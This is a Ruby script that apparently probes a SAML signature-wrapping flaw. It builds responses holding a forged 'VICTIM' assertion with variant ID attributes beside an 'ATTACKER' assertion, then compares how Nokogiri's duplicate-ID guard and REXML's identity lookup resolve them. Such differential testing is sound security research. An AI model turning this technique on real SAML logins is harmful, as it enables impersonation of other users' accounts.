gem 'rexml','3.2.6'; gem 'nokogiri','1.16.5'
require 'rexml/document'; require 'rexml/xpath'; require 'nokogiri'
P="urn:oasis:names:tc:SAML:2.0:protocol"; A="urn:oasis:names:tc:SAML:2.0:assertion"
X="ID_GEN"
NS={'p'=>P,'a'=>A}

def mk(forged_id_attr)
  <<XML
<p:Response xmlns:p="urn:oasis:names:tc:SAML:2.0:protocol" xmlns:a="urn:oasis:names:tc:SAML:2.0:assertion" xmlns:xx="http://x/">
  <a:Assertion #{forged_id_attr}><a:Subject><a:NameID>VICTIM</a:NameID></a:Subject></a:Assertion>
  <a:Assertion ID="ID_GEN"><a:Subject><a:NameID>ATTACKER</a:NameID></a:Subject></a:Assertion>
</p:Response>
XML
end

variants = {
  "plain ID (control)"   => 'ID="ID_GEN"',
  "xx:ID prefixed"       => 'xx:ID="ID_GEN"',
  "saml-ns ID (a:ID)"    => 'a:ID="ID_GEN"',
  "no id on forged"      => '',
}

variants.each do |label, attr|
  xml = mk(attr)
  puts "===== #{label} : forged attr=[#{attr}] ====="
  # Nokogiri signature-path view
  begin
    nd = Nokogiri::XML(xml){|c| c.strict.nonet}
    rn = nd.xpath("//*[@ID=$id]", nil, {'id'=>X})
    puts "  NOKOGIRI //*[@ID=X] count=#{rn.length} guard_rejects=#{rn.length>1}"
  rescue => e
    puts "  NOKOGIRI ERR #{e.class}: #{e.message[0,80]}"
  end
  # REXML served-identity view
  begin
    rd = REXML::Document.new(xml).root
    node = REXML::XPath.first(rd, "/p:Response/a:Assertion[@ID=$id]/a:Subject/a:NameID", NS, {'id'=>X})
    puts "  REXML served NameID=#{node && node.text}"
  rescue => e
    puts "  REXML ERR #{e.class}: #{e.message[0,80]}"
  end
end
